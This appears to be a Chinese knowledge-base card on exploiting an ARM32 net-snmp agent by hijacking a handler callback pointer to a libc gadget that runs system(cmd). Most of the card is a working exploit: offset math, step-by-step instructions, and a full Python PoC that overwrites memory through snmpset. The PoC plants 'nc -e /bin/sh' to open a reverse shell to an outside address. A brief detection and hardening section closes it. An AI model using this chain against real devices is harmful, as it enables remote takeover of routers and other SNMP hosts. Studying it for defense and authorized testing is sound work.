---
id: binary-pwn-rop-arm32-snmp-handler-funcptr-hijack-pc-relative-gadget-system
title: 任意地址读写劫持 net-snmp handler 回调指针（v8[3]）为 libc 的 pc 相对加载 gadget：两处数据槽写 system 与命令串地址，snmpget 触发 blx r3 执行 system(cmd)
type: scenario
domain: binary
path: binary/pwn/rop
technique: arm32-snmp-handler-funcptr-hijack-pc-relative-gadget-system
tags:
- pwn
- arm
- arm32
- rop
- gadget
- net-snmp
- snmp
- function-pointer
- arbitrary-write
- router
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1340
  verified_at: '2026-12-17T01:40:27+08:00'
  notes: V1340 已对照原文全文核对：netsnmp_call_handler 的 v8[3] 回调调用、偏移链 0x5e4/0x818/0x507e8/0x43210/0x596bc/0x80394/0x80398/0x80420/0xd29f0、ROPgadget 0x596bc 指令序列、写两处数据槽+命令串+覆盖 handler 指针再 snmpget 触发的 PoC 流程与原文逐项一致，卡片 PoC 已把原文 Python2 的 / 修正为 // 并加 s32 有符号转换。原文未给受影响版本，未设置。未实机复现。
url: /docs/binary/pwn/rop/binary-pwn-rop-arm32-snmp-handler-funcptr-hijack-pc-relative-gadget-system/
draft: false
kb_aliases:
- net-snmp handler 指针劫持
- netsnmp_call_handler 回调劫持
- SNMP handler function pointer hijack
- 'ldr r3, [pc, #0x3c] gadget system'
- snmpget 触发 RCE
- v8[3] 函数指针劫持
- ARM pc 相对加载 gadget
---

## 一句话结论

已有任意地址读写时，先读 `mib_address - 0x5e4` 处已注册的 handler 函数指针泄漏 mib 共享库与 libc 基址；再把 netsnmp_call_handler 中 `v10 = v8[3]; … v10(v8, v9, v6, v7);` 使用的 handler 回调指针改为 libc 的一条 pc 相对加载 gadget（`ldr r3,[pc,#0x3c]; ldr r2,[pc,#0x3c]; add r3,pc,r3; ldr r0,[pc,r2]; ldr r3,[r3]; blx r3`），在它派生到的两个 libc 可写数据槽分别写入 `system` 地址与命令串地址、在命令串槽写入 `nc -e /bin/sh <ip> <port>`，最后 snmpget 一次触发 handler 调用即得 `system(cmd)` 反弹 shell。

## 原理

- net-snmp agent 的 `netsnmp_call_handler` 从 handler 注册结构 `v8` 取回调并调用：`v10 = (int (__fastcall *)(int *, int, int *, int))v8[3]; if (!v10) break; ... result = v10(v8, v9, v6, v7);`。该回调指针存在内存固定的相对位置（本例 `mib_address - 0x5e4`），由前一步任意地址读即可读出真值 `handle_addr`（`handle_greatMiscSensorsDevice` 的实际地址）。
- 泄漏换算：`mibso_base = handle_addr - 0x818`、`libcso_base = handle_addr + 0x507e8`（同版本库文件静态偏移，换版本/换固件需按本地文件重算）。
- 目标 gadget（libc.so 偏移 `0x596bc`）：`ldr r3, [pc, #0x3c]; ldr r2, [pc, #0x3c]; add r3, pc, r3; ldr r0, [pc, r2]; ldr r3, [r3]; blx r3`。两次 pc 相对 ldr 取出的字相加后，`add r3, pc, r3` 得到 libc 内数据槽（本例 `libcso_base + 0x80394` / `+ 0x80398`）；`ldr r3, [r3]` 从槽 1 取函数指针，`ldr r0, [pc, r2]` 把槽 2 的内容当第一个参数（指向命令串），`blx r3` 调用。
- 于是执行 `system(cmd)` 只需四处任意写：槽 `0x80394` ← `system` 地址（本例 libc+0x43210）；槽 `0x80398` ← `cmd_addr`（libc+0x80420）；`cmd_addr` 起 4 字节对齐地写 `"nc -e /bin/sh <ip> <port>\x00"`（尾部补齐）；handler 指针（`mib_address - 0x5e4`）← gadget 地址（libc+0x596bc）。
- 之所以不能直接把 handler 指针换成 `system`：handler 调用的 r0 是请求结构指针而非受控字符串；需要用这类“设 r0 再间接调用”的 gadget 把参数换掉，所以该 gadget 等价于 `blx system(cmd_addr)`。

## 触发条件

- 已具备 4 字节对齐的任意地址读/写原语（如 SNMP MIB 负索引，见关联卡）；能读 `mib_address` 相对偏移处取到 handler 指针。
- 目标为 ARM32 的 net-snmp `snmpd` + 自定义标量 MIB；libc.so 与 mib 共享库偏移已知（同固件/同构建可复现），且 libc 中存在 pc 相对加载后 `blx r3` 的 gadget，其派生到的两个目标是可写数据槽。
- 可发起一次 handler 触发（对任一带此回调的自定义 OID snmpget/snmpset）。

## 利用步骤

1. 用任意读 `read(-0x5e4)` 得到 `handle_addr`；算 `mibso_base`、`libcso_base`，并注意 `mib_address = mibso_base + 0xd29f0`（写偏移以它为基准，`offset = target - mib_address`）。
2. 在目标 libc.so 上 `ROPgadget --binary ./libc.so` 找 `ldr r3, [pc, #0x3c] ; ldr r2, [pc, #0x3c] ; add r3, pc, r3 ; ldr r0, [pc, r2] ; ldr r3, [r3] ; blx r3`（或同类可设 r0 再 blx 的 gadget），确认其派生的数据槽地址与 system 偏移。
3. 写 `libc+0x80394 = system_addr`、`libc+0x80398 = cmd_addr`（`libc+0x80420`）；从 `cmd_addr` 起分 dword 写入命令串（如 `"nc -e /bin/sh 192.168.1.100 1234\x00"` 补齐到 4 字节倍数）。
4. 写 `mib_address - 0x5e4 = libc+0x596bc`（覆盖 handler 回调指针）。
5. `snmpget -v 1 -c public <ip> 1.3.6.1.4.1.2021.13.32.1.0` 触发 `netsnmp_call_handler` → gadget → `system(cmd)`；本机监听 1234 收反弹 shell。

## PoC

```python
import os
from pwn import *
ip = "192.168.1.100"
IDX = "1.3.6.1.4.1.2021.13.32.1.0"
DEV = "1.3.6.1.4.1.2021.13.32.2.0"

def read(offset):                              # offset 相对 mib_address
    os.system("snmpset -v 1 -c public %s %s i %d" % (ip, IDX, offset // 4))
    p = process("snmpget -v 1 -c public %s %s" % (ip, DEV), shell=True)
    p.recvuntil(b"INTEGER: ")
    v = int(p.recvline().strip()) & 0xffffffff
    p.close()
    return v

def write(offset, value):                      # value: 32 位有符号
    os.system("snmpset -v 1 -c public %s %s i %d" % (ip, IDX, offset // 4))
    os.system("snmpset -v 1 -c public %s %s i %d" % (ip, DEV, value))

def s32(v):
    return v - (1 << 32) if v & 0x80000000 else v

handle   = read(-0x5e4)                        # 已注册 handler 函数指针
mibso    = handle - 0x818
libc     = handle + 0x507e8
system_a = libc + 0x43210                      # 偏移按目标 libc.so 重算
gadget   = libc + 0x596bc
cmd_addr = libc + 0x80420
base     = mibso + 0xd29f0                     # == mib_address

write(libc + 0x80394 - base, s32(system_a))
write(libc + 0x80398 - base, s32(cmd_addr))
cmd = b"nc -e /bin/sh 192.168.1.100 1234\x00"
cmd = cmd.ljust((len(cmd) + 3) // 4 * 4, b"1")
for i in range(0, len(cmd), 4):
    write(cmd_addr + i - base, s32(u32(cmd[i:i+4])))
write(-0x5e4, s32(gadget))                     # 覆盖 handler 回调指针
os.system("snmpget -v 1 -c public %s %s" % (ip, IDX))   # 触发
```

```text
# 0x5e4/0x818/0x507e8/0x43210/0x596bc/0x80394/0x80398/0x80420/0xd29f0 均为原文某构建的偏移，
# 实际需按目标固件的 libc.so / mib 共享库用 readelf/nm/ROPgadget 重算。
```

说明：仅用于授权测试；未对真实设备执行。写入 32 位原始值经 `s32()` 转有符号十进制才能被 snmpset 的 `i` 接受。

## 变体与关联

- 变体：`ldr r3,[pc,#..]…blx r3` 可换成其他能把 r0 设为可控指针再间接调用的 gadget（如 `ldr r0,[pc,#..]; …; blx r3`、或 `mov r0, rX; blx r3` 型）；也可把 handler 指针改成栈迁移 gadget 走完整 ROP 链，或以 `system("/bin/sh")` 以外的命令实现写文件等目的。
- 关联：[[binary-pwn-snmp-mib-scalar-negative-index-arbitrary-rw]]（提供任意地址读写的负索引 MIB handler 原语）。
- 关联：[[binary-pwn-rop-arm32-composed-gadget-r0-from-r7-blx-r3]]（ARM32 组合 gadget 设参+间接调用同类思路）、[[binary-pwn-rop-arm32-ret2libc-bl-callsite-continuation]]。
- 边界：libc 版本变化则全部偏移失效；`mib_address` 基准靠 `mibso_base + 0xd29f0` 推算，或已由任意读泄漏；数据槽若为只读/被占用需换 gadget；开启 CFI 后 handler 指针指向 libc 会被拦。

## 检测与防御

- 加固：PIE+ASLR 下仍需先泄漏（本链靠任意读）；更有效的是 CFI/ARMv8.5 BTI 类控制流完整性、最小化可写函数指针结构（只读化 handler 注册表）、传感器/设备类自定义 MIB 不提供 snmpset。
- 配置：SNMP community 只读、限制 UDP 161 来源、关掉不必要的 snmpd 扩展模块。
- 检测：snmpd 进程出现异常外连（反弹 shell）；同一来源对自定义 OID 大量 snmpset 负整数参数并伴随 snmpget 触发；handler 回调地址落入 libc 段属异常（可结合审计日志/内存监控）。
